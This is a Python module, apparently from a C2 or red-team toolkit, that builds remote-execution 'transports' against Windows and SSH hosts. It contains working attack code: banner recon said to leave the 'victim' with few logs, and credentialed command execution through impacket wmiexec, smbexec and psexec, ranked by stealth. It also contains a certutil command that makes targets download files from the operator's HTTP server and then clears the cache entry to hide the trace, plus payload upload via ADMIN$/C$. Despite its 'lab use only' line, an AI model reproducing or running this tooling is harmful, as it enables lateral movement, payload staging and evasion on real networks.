"""Connection transports for connect-time recon (see
files/connection_transport_research.md for rationale + noise ranking).

Uniform primitives — every transport gives the onboard loop:

    t = <Transport>(host, user, password=...[, key_path=...])
    t.open()                      # auth / session setup
    res = t.run(cmd)              # {"status","stdout","exit_code"}
    ok = t.put(local, remote)     # native if possible, else PULL fallback
    t.close()

reach_probe(host) is the credential-FREE first step: TCP banners on the
standard ports. Nothing here ever logs passwords; impacket CLI transports
take creds in argv (see class docstring caveat). Lab use only.
"""
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

DEFAULT_PORTS = (22, 445, 135, 5985, 5986, 3389)


# ────────────────────────── reach_probe (no creds) ──────────────────────────
def _grab_banner(ip, port, payload=None, wait=2.0):
    s = socket.create_connection((ip, port), timeout=wait)
    s.settimeout(wait)
    try:
        if payload:
            s.sendall(payload)
        data = b""
        try:
            while len(data) < 4096:
                chunk = s.recv(1024)
                if not chunk:
                    break
                data += chunk
                if b"\n" in data or len(data) > 700:
                    break
        except socket.timeout:
            pass
        return data
    finally:
        s.close()


def parse_ssh_banner(raw: bytes) -> str:
    txt = raw.decode("latin1", "replace")
    m = re.search(r"SSH-[\d.]+-(\S+)", txt)
    return m.group(1) if m else ""


def parse_winrm(raw: bytes) -> bool:
    txt = raw.decode("latin1", "replace")
    return ("Microsoft-HTTPAPI" in txt or "WS-Management" in txt
            or "Negotiate" in txt or "NTLM" in txt)


def parse_rdp_cookie(raw: bytes) -> str:
    """Heuristic X.224 classification (research doc §T0): presence of an RDP
    Negotiation Request/Response header with HYBRID flag = NLA/CredSSP gate;
    otherwise just report the TPDU code. Intentionally conservative — the
    probe only narrows transport choices, it never asserts."""
    if len(raw) < 6:
        return "closed?"
    if b"\x01\x08" in raw or b"\x02\x08" in raw:      # NEG_REQ/RESP + HYBRID
        return "listening (NLA/CredSSP required)"
    code = raw[5] & 0xF0        # TPKT(4) + LI(1) + code: CC=0xD0 ER=0x80
    if code == 0xD0:
        return "listening (X.224 confirm, no NLA gate seen)"
    if code == 0x80:
        return "listening (X.224 error PDU)"
    return "listening (unclassified)"


def reach_probe(ip: str, ports=DEFAULT_PORTS, timeout=2.0) -> dict:
    """Credential-free capability recon. Banners leak: OpenSSH_for_Windows
    (OS!), WSMan listener presence, RDP NLA posture. Victim logs ~nothing."""
    out = {"ip": ip, "open": {}, "hints": {}}
    for p in ports:
        try:
            if p == 22:
                b = _grab_banner(ip, p, wait=timeout)
                ident = parse_ssh_banner(b)
                out["open"]["22"] = True
                out["hints"]["ssh_id"] = ident
                if "Windows" in ident:
                    out["hints"]["os_guess"] = "windows"
            elif p == 5985:
                b = _grab_banner(ip, p, payload=b"GET /wsman HTTP/1.0\r\n\r\n",
                                 wait=timeout)
                out["open"]["5985"] = True
                out["hints"]["winrm"] = parse_winrm(b)
            elif p == 3389:
                cr = (b"\x03\x00" + (11).to_bytes(2, "big") + b"\xe0\x00"
                      + b"\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00")
                b = _grab_banner(ip, p, payload=cr, wait=timeout)
                out["open"]["3389"] = True
                out["hints"]["rdp"] = parse_rdp_cookie(b)
            else:
                s = socket.create_connection((ip, p), timeout=timeout)
                s.close()
                out["open"][str(p)] = True
        except OSError:
            out["open"][str(p)] = False
    out["transports"] = suggest_transports(out)
    return out


def suggest_transports(probe: dict) -> list:
    """Ladder order (research §4): quietest-capable first; psexec never auto."""
    o = probe.get("open", {})
    t = []
    if o.get("22"):
        t.append("ssh")
    if o.get("5985") and probe.get("hints", {}).get("winrm"):
        t.append("winrm")
    if o.get("445") or o.get("135"):
        t.append("wmi")
        t.append("smb")
    return t


def ntlm_user(user: str, domain: str = "WORKGROUP") -> str:
    """pywinrm/impacket want DOMAIN\\\\user for local accounts on standalone
    hosts; NTLM on a workgroup box accepts any domain prefix."""
    return user if "\\" in user else f"{domain}\\{user}"


# ───────────────────────────── transports ─────────────────────────────
class TransportError(RuntimeError):
    pass


class Transport:
    name = "base"

    def __init__(self, ip, user, password=None):
        self.ip, self.user, self.password = ip, user, password

    def open(self) -> None:
        raise TransportError("abstract")

    def run(self, cmd, timeout=90) -> dict:
        raise TransportError("abstract")

    def put(self, local_path, remote_path) -> bool:
        """Default: pull-channel (works behind ANY run-capable transport)."""
        return pull_put(self, local_path, remote_path)

    def close(self) -> None:
        pass


def _serve_one_file(directory, filename):
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path.lstrip("/") != filename:
                self.send_error(404)
                return
            with open(os.path.join(directory, filename), "rb") as fh:
                data = fh.read()
            self.send_response(200)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *a):     # silence
            pass

    srv = ThreadingHTTPServer(("0.0.0.0", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def _lan_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


def pull_put(t: "Transport", local_path: str, remote_path: str) -> bool:
    """Stage a file using only run(): scoped one-file HTTP server on the
    operator box + certutil fetch into the user profile. Never needs ADMIN$
    or LocalAccountTokenFilterPolicy (research §5)."""
    srv = _serve_one_file(os.path.dirname(os.path.abspath(local_path)),
                          os.path.basename(local_path))
    url = f"http://{_lan_ip()}:{srv.server_port}/{os.path.basename(local_path)}"
    try:
        rdir = remote_path.replace("/", "\\").rsplit("\\", 1)[0]
        t.run(f'cmd /c if not exist "{rdir}\\" mkdir "{rdir}"')
        res = t.run(f'cmd /c certutil -urlcache -split -f "{url}" '
                    f'"{remote_path}" >nul 2>&1 & certutil -URLCache -Delete '
                    f'{url} >nul 2>&1')
        chk = t.run(f'cmd /c if exist "{remote_path}" echo PULLED_OK')
        return "PULLED_OK" in (chk.get("stdout") or "")
    finally:
        srv.shutdown()
        srv.server_close()


class SSHTransport(Transport):
    """Relay through the C2 server's ssh module (as today) via injected
    send(module, payload) callable — keeps the mock-testable path."""
    name = "ssh"

    def __init__(self, ip, user, password, key_path, send):
        super().__init__(ip, user, password)
        self.key_path = key_path
        self._send = send
        self.sid = f"transport-ssh-{ip}"

    def open(self):
        p = {"action": "connect", "session_id": self.sid, "host": self.ip,
             "username": self.user}
        if self.password:
            p["password"] = self.password
        if self.key_path:
            p["key_path"] = self.key_path
        r = self._send("ssh", p)
        if r.get("status") != "ok":
            raise TransportError((r.get("message") or r.get("stderr")
                                  or "ssh connect failed")[:160])

    def run(self, cmd, timeout=90):
        r = self._send("ssh", {"action": "exec", "session_id": self.sid,
                               "command": cmd, "timeout": timeout + 5})
        r.setdefault("stdout", "")
        r.setdefault("exit_code", -1)
        return r

    def put(self, local_path, remote_path):
        r = self._send("ssh", {"action": "upload", "session_id": self.sid,
                               "local_path": local_path,
                               "remote_path": remote_path})
        return r.get("status") == "ok"

    def close(self):
        try:
            self._send("ssh", {"action": "disconnect", "session_id": self.sid})
        except Exception:
            pass


class WinRMTransport(Transport):
    """pywinrm, NTLM over 5985 (NEVER basic — it would send cleartext creds;
    the constructor refuses password-less/basic). run() only; upload via the
    pull-channel. Detection: WinRM op-log 91 + wsmprovhost parent."""
    name = "winrm"

    def __init__(self, ip, user, password=None):
        super().__init__(ip, user, password)
        if not password:
            raise TransportError("winrm requires a password (NTLM)")

    def open(self) -> None:
        import winrm  # lazy: only needed when this transport is used
        pw = self.password or ""
        if not pw:
            raise TransportError("winrm requires a password (NTLM)")
        self.s = winrm.Session(f"http://{self.ip}:5985/wsman",
                               auth=(ntlm_user(self.user), pw),
                               transport="ntlm", read_timeout=120)

    def run(self, cmd, timeout=90):
        r = self.s.run_cmd(f"cmd /c {cmd}")
        return {"status": "ok", "exit_code": r.status_code,
                "stdout": r.std_out.decode("latin1", "replace"),
                "stderr": r.std_err.decode("latin1", "replace")}

# ───────────────────────── impacket transports ─────────────────────────
def _impacket_script(script: str):
    d = os.path.dirname(sys.executable)
    p = os.path.join(d, f"impacket-{script}")
    return p if os.path.isfile(p) else shutil.which(f"impacket-{script}")


class ImpacketExecTransport(Transport):
    """One-shot remote exec via impacket console scripts (wmiexec: WmiPrvSE
    child fingerprint, no 7045/5145 service+share alerts — the quieter of the
    three; smbexec: no service but ADMIN$ temp-file churn). CAVEAT (research
    §7): the CLIs take creds in ARGV → visible in the OPERATOR box's process
    list only, never in our logs; refactor to impacket library calls if the
    lab ever shares these scripts. put(): native ADMIN$ upload (needs LTAP
    on the target) else automatic pull-channel fallback."""
    name = "wmi"
    _script = "wmiexec"
    _exec_flags = ["-no-output"]

    def __init__(self, ip, user, password=None):
        super().__init__(ip, user, password)
        if not password:
            raise TransportError(f"{self.name} requires a password")
        self.bin = _impacket_script(self._script)
        if not self.bin:
            raise TransportError(f"impacket-{self._script} not installed")
        self.target = f"{ntlm_user(user)}:{password}@{ip}"

    def open(self) -> None:
        pass

    def run(self, cmd, timeout=90):
        argv = [self.bin, "-shell-type", "command", *self._exec_flags,
                self.target, cmd]
        try:
            p = subprocess.run(argv, capture_output=True, timeout=timeout,
                               text=True, errors="replace")
        except subprocess.TimeoutExpired:
            return {"status": "error", "message": "impacket exec timeout",
                    "stdout": "", "exit_code": -1}
        out = p.stdout
        # strip impacket banner noise (lines before first real output vary;
        # callers parse content markers, so keep raw + a cleaned view)
        return {"status": "ok", "exit_code": p.returncode, "stdout": out,
                "stderr": p.stderr[:800]}

    def put(self, local_path, remote_path) -> bool:
        if self._put_native(local_path, remote_path):
            return True
        return pull_put(self, local_path, remote_path)

    def _put_native(self, local_path, remote_path) -> bool:
        """ADMIN$-based upload via impacket library (LTAP-gated on target)."""
        try:
            from impacket.smbconnection import SMBConnection
            u, p = self.target.rsplit("@", 1)[0].split(":", 1)
            dom, u = u.split("\\", 1) if "\\" in u else ("", u)
            c = SMBConnection(self.ip, self.ip)
            c.login(u, p, domain=dom)
            share, rel = _split_share_path(remote_path)
            c.connectTree(share)
            with open(local_path, "rb") as fh:
                c.putFile(share, rel, fh.read)
            c.logoff()
            return True
        except Exception:
            return False


class SmbExecTransport(ImpacketExecTransport):
    name = "smb"
    _script = "smbexec"


class PsExecTransport(ImpacketExecTransport):
    """LOUD (7045 PSEXESVC + ADMIN$ write). Excluded from auto ladder by
    design; must be requested explicitly (research §2 T4)."""
    name = "psexec"
    _script = "psexec"
    _exec_flags = []


def _split_share_path(remote_path: str):
    """C:\\Users\\x\\f.exe -> ('C$', 'Users\\x\\f.exe') (ADMIN$ form for shares)."""
    r = remote_path.replace("/", "\\")
    if r.upper().startswith("C:\\"):
        return "C$", r[3:]
    if r.upper().startswith("\\\\"):
        parts = r.strip("\\").split("\\", 2)
        return parts[1], (parts[2] if len(parts) > 2 else "")
    return "ADMIN$", r.split(":", 1)[-1].lstrip("\\")


# ───────────────────────────── ladder ─────────────────────────────
def open_transport(kind: str, ip: str, user: str, password= None,
                   key_path=None, send=None) -> Transport:
    """Build + open; TransportError bubbles to the ladder in target_onboard."""
    if kind == "ssh":
        t = SSHTransport(ip, user, password, key_path, send=send)
    elif kind == "winrm":
        t = WinRMTransport(ip, user, password)
    elif kind == "wmi":
        t = ImpacketExecTransport(ip, user, password)
    elif kind == "smb":
        t = SmbExecTransport(ip, user, password)
    elif kind == "psexec":
        t = PsExecTransport(ip, user, password)
    else:
        raise TransportError(f"unknown transport: {kind}")
    t.open()
    return t

